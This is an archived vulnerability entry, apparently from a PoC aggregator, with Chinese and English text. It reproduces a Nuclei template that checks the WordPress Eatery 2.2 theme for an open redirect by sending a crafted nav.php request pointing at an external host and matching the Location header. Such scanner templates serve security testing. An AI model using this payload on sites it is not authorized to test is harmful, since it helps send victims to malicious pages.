---
title: 'eatery-restaurant-open-redirect: WordPress Eatery 2.2 - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress Eatery
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/eatery-restaurant-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/bO2OvczpP0iupq9JQMHZHNt_1sU3dZHKh9DQyRah_v-bAFoUX2Ad6-iFpzKoojRxJslX7TR0S0xzI3ZAPOwAgP5dW8Letw-1wB9-71YJKze2
references:
- https://cxsecurity.com/issue/WLB-2020030183
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/eatery-restaurant-open-redirect.yaml
---

# eatery-restaurant-open-redirect: WordPress Eatery 2.2 - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bO2OvczpP0iupq9JQMHZHNt_1sU3dZHKh9DQyRah_v-bAFoUX2Ad6-iFpzKoojRxJslX7TR0S0xzI3ZAPOwAgP5dW8Letw-1wB9-71YJKze2) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress Eatery
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Eatery theme 2.2 contains an open redirect vulnerability. The theme accepts a user-controlled input that specifies a link to an external site. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: eatery-restaurant-open-redirect

info:
  name: WordPress Eatery 2.2 - Open Redirect
  author: 0x_Akoko
  severity: medium
  description: |
    WordPress Eatery theme 2.2 contains an open redirect vulnerability. The theme accepts a user-controlled input that specifies a link to an external site. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://cxsecurity.com/issue/WLB-2020030183
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
  metadata:
    max-request: 1
  tags: wordpress,wp-theme,redirect,wp,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/themes/eatery/nav.php?-Menu-=https://interact.sh/"

    matchers:
      - type: regex
        part: header
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?://|//)?(?:[a-zA-Z0-9\-_\.@]*)interact\.sh.*$'
# digest: 4b0a00483046022100d7c3e5bf6e30ebb71a17697c63f32d0e13a1e3c13524afb15931c5fa8484bae7022100eaa212f8cec8ea2a45efae595288d95abe88e90d3d2d5c001b3d7dea84bfff03:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_eatery-restaurant-open-redirect-wordpress-eatery-2-2-open-redirect.yaml`](../../pocs/2025/2025_eatery-restaurant-open-redirect-wordpress-eatery-2-2-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/eatery-restaurant-open-redirect.yaml
- https://cxsecurity.com/issue/WLB-2020030183
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/eatery-restaurant-open-redirect.yaml
